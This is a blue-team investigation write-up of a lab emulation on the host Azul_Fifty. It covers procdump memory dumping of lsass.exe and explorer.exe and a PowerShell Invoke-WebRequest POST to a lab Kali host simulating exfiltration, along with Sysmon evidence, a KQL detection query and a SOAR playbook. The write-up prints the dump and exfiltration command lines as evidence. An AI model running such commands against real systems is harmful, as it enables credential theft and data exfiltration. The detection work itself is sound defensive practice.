# 🔲 Investigation Case
# Threat Hunting: OS Credential Dumping & Data Exfiltration (T1003 & T1048)
**Analyst:** Magdalena Domínguez  
**Date:** 17 September 2026  
**Status:** Completed  

![Sysmon](https://img.shields.io/badge/Sysmon%20Telemetry-4B275F?style=flat-square&logo=sysinternals&logoColor=white)
![PowerShell](https://img.shields.io/badge/PowerShell%20Forensics-5391FE?style=flat-square&logo=powershell&logoColor=white)
![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT&CK%C2%AE-FF6600?style=flat-square)
![Microsoft Sentinel](https://img.shields.io/badge/Microsoft%20Sentinel-0078D4?style=flat-square&logo=microsoft&logoColor=white)
![KQL](https://img.shields.io/badge/KQL-00509E?style=flat-square&logo=microsoft&logoColor=white)
![SOAR (Logic Apps)](https://img.shields.io/badge/SOAR%20(Logic%20Apps)-5C2D91?style=flat-square&logo=azure&logoColor=white)
![True Positive](https://img.shields.io/badge/Verdict-True%20Positive-E50000?style=flat-square)

---
## ▪️ 1. Executive Summary

This investigation documents a **controlled multi-stage adversary emulation** executed on the lab endpoint `Azul_Fifty` to validate detection and SOAR automation workflows. Using the Sysinternals `procdump` utility, an initial attempt to dump `lsass.exe` was followed by a pivot to dump the memory of `explorer.exe` to disk.

Shortly afterwards, a controlled PowerShell HTTP POST request (`Invoke-WebRequest`) was generated toward a local laboratory host (`192.168.1.8:8080`) carrying a benign test payload string to simulate post-dump exfiltration telemetry. Correlating Sysmon Event IDs 1, 11, and 3 alongside `PSReadLine` history demonstrates end-to-end KQL hunting logic and automated Microsoft Sentinel SOAR alerting.

**Classification:** Controlled Emulation (True Positive Detection Validation).  
**Production Response (Simulated):** Immediate network containment of `Azul_Fifty`, credential rotation for the affected user, and escalation to Incident Response.


> 📖 **Standard Operating Procedure (SOP):** This end-to-end analysis, covering credential dumping telemetry and data exfiltration, follows the detection workflows defined in my [Threat Hunting Playbook: LSASS Access & Credential Dumping](/02-Threat-Hunting-Playbooks/lsass-access/README.md).
---

## ▪️ 2. MITRE ATT&CK Mapping

| Tactic | Technique | Description |
| :--- | :--- | :--- |
| **Credential Access (TA0006)** | [T1003.001 - OS Credential Dumping: LSASS Memory](https://attack.mitre.org/techniques/T1003/001/) | Attempted memory dump of `lsass.exe` using `procdump` *(Emulation Trigger)*. |
| **Credential Access (TA0006)** | [Process Memory Dumping (Secondary Target)](https://attack.mitre.org/techniques/T1003/) | Successful memory dump of `explorer.exe` documented as suspicious memory access rather than confirmed credential extraction. |
| **Exfiltration (TA0010)** | [T1048 - Exfiltration Over Alternative Protocol](https://attack.mitre.org/techniques/T1048/) | *Detection Context / Emulation:* Outbound HTTP POST over non-standard port `8080` to a local lab receiver (`192.168.1.8`) simulating egress traffic. |

---

## ▪️3. Triage & Evidence Analysis

The investigation followed a chronological analysis of Sysmon telemetry and host-based artifacts to reconstruct the attack chain.

### 🔻 Phase 1: Credential Access Attempt (Execution)
The adversary initially executed `procdump.exe` targeting the Local Security Authority Subsystem Service (LSASS). When this failed, they pivoted to target the `explorer.exe` process, a common secondary target for credential harvesting.

**Evidence: Sysmon Event ID 1 (Process Create)**
*   **Timestamp:** `2026-09-17 00:02:58`
*   **Image:** `C:\SOC-Lab\procdump64.exe` *(Note: The 64-bit version was automatically invoked to interact with the 64-bit explorer process).*
*   **Command Line:** `.\procdump.exe -accepteula -ma explorer.exe explorer_dump.dmp`
*   **User Context:** `Azul_Fifty\magda`

![Event ID 1](./images/sysmon-1.png)
> *Figure 1: Sysmon Event ID 1 capturing the execution of Procdump targeting explorer.exe.*



### 🔻 Phase 2: Memory Dump Creation Validation
Following the execution, Sysmon telemetry was analysed to confirm if the memory dump was successfully written to disk. Event ID 11 confirms the successful extraction of the process memory, indicating a bypass of initial credential dumping restrictions.

**Evidence: Sysmon Event ID 11 (File Create)**
*   **Timestamp (UTC):** `2026-09-17 00:02:58.946`
*   **Target File Created:** `C:\SOC-Lab\explorer_dump.dmp`
*   **Process Executable:** `C:\SOC-Lab\procdump64.exe`

![Event ID 11](./images/sysmon-event-11.png)
> *Figure 2: Sysmon Event ID 11 confirming the successful creation of the memory dump file on disk.*

*Note on Telemetry Gaps: Sysmon Event ID 10 (Process Access) was not generated during the dumping of explorer.exe due to standard Sysmon configuration exclusions designed to reduce log fatigue. However, the attack chain was successfully reconstructed by correlating Event IDs 1 and 11.*

### 🔻 Phase 3: Simulated Data Exfiltration Telemetry
Forensic review of the PowerShell history (`PSReadLine`) revealed an `Invoke-WebRequest` command sending an HTTP POST request to the laboratory Kali Linux host (`192.168.1.8:8080`):

**PSReadLine Artifact:**
`Invoke-WebRequest -Uri http://192.168.1.8:8080 -Method Post -Body "Exfiltracion de datos" -UseBasicParsing`

Correlation with Sysmon Event ID 3 confirmed the outbound TCP connection from `powershell.exe` to the private RFC 1918 lab receiver (`kali.broadband`).

**Evidence: Sysmon Event ID 3 (Network Connection)**
- **Timestamp:** `2026-09-17 00:15:58.832 (UTC)`
- **Source Image:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
- **Destination IP / Port:** `192.168.1.8:8080` *(Internal lab host simulating a C2 receiver)*
- **Destination Hostname:** `kali.broadband`

*Evidence Scope Note:* The captured `PSReadLine` command transmits a benign test string (`"Exfiltracion de datos"`) to a local lab host rather than transferring `explorer_dump.dmp` to external internet infrastructure. In a production investigation, confirming actual file exfiltration would require payload/proxy inspection or correlating file-read telemetry on the `.dmp` artefact.



![Event ID 3](./images/event-3.png)
> *Figure 3: Sysmon Event ID 3 confirming the outbound network connection to the offensive Kali Linux host over port 8080.*

---
## ▪️ 4. Threat Hunting Logic (KQL)
To proactively surface this sequence in Microsoft Sentinel or Defender, the following proof-of-concept KQL query correlates `procdump` execution targeting high-value processes with subsequent PowerShell outbound web connections within a 15-minute window:

```k
// 1. Detect Procdump execution targeting high-value processes (Sysmon Event ID 1)
let DumpExecution = Sysmon_Event_1_Table // Replace with your SIEM schema (e.g., Event / DeviceProcessEvents)
| where Image has_any ("procdump.exe", "procdump64.exe")
| where CommandLine has_any ("lsass.exe", "explorer.exe", "winlogon.exe")
| project DumpTime = TimeGenerated, Computer, User, DumpProcessId = ProcessId;
//
// 2. Correlate with PowerShell outbound connections (Sysmon Event ID 3)
Sysmon_Event_3_Table // Replace with your SIEM schema (e.g., Event / DeviceNetworkEvents)
| where Image endswith "powershell.exe"
| where DestinationPort in (80, 443, 8080)
| join kind=inner (DumpExecution) on Computer, User
// 3. Restrict to outbound connections shortly after the memory dump
| where TimeGenerated between (DumpTime .. (DumpTime + 15m))
| project AttackTime = TimeGenerated, Computer, User, DumpTime, DestinationIp, DestinationPort
```
> Detection Engineering Note: Joining on Computer and User within a time window identifies behavioural correlation rather than strict causality. In production environments, enrich this rule with Sysmon Event ID 11 (.dmp file creation), ProcessGuid lineage, or proxy/firewall byte-transfer logs to reduce false positives.

![KQL Detection Results](./images/KQL-2.png)
> *Figure 4: KQL query execution confirming the correlation between the credential dumping attempt and the subsequent PowerShell exfiltration.*

---


## ▪️ 5. Conclusion & Response Actions

This controlled emulation validated end-to-end visibility across process creation (Sysmon 1), dump file creation (Sysmon 11), outbound PowerShell telemetry (Sysmon 3), and `PSReadLine` artefacts. While the laboratory POST request carried a benign test string to an internal receiver rather than exfiltrating `explorer_dump.dmp`, the sequence provides a reliable behavioural pattern for KQL hunting and SOAR alerting.

**Recommended Production Remediation & Detection Tuning:**

1. **Network Controls:** Implement egress filtering to block outbound connections on non-standard HTTP ports (e.g., `8080`) from standard user endpoints to untrusted subnets.
2. **Endpoint Controls (EDR):** Trigger high-severity alerts when `procdump.exe` or `procdump64.exe` targets sensitive system processes (`lsass.exe`, `explorer.exe`, `winlogon.exe`).
3. **PowerShell Visibility:** Enforce PowerShell Constrained Language Mode and Script Block Logging (Event ID `4104`) to restrict and audit web cmdlets (`Invoke-WebRequest`) used by non-administrative accounts.
---

## ▪️ 6. Automated Incident Response (SOAR)
To reduce alert fatigue and accelerate L1 triage, a Microsoft Sentinel SOAR playbook (Logic App) was engineered to automatically respond to this specific threat detection. 

When the KQL analytic rule triggers, the playbook extracts the incident parameters and automatically dispatches an enriched notification to the SOC analysts, ensuring immediate visibility and prompting rapid containment of the compromised endpoint.

**Playbook Workflow:** `Sentinel Incident Trigger` ➔ `Extract Dynamic Variables` ➔ `Automated Triage Email (Outlook)`

![SOAR Playbook Configuration](./images/SOAR.png)
> *Figure 5: Azure Logic App designer showing the dynamic content injection for the automated SOC alert.*

---

## ▪️7. Author 

**Magda Dominguez**  
*SOC Analyst (L1-ready) Bristol, UK*  
Focused on Blue Team operations, detection engineering and log analysis.
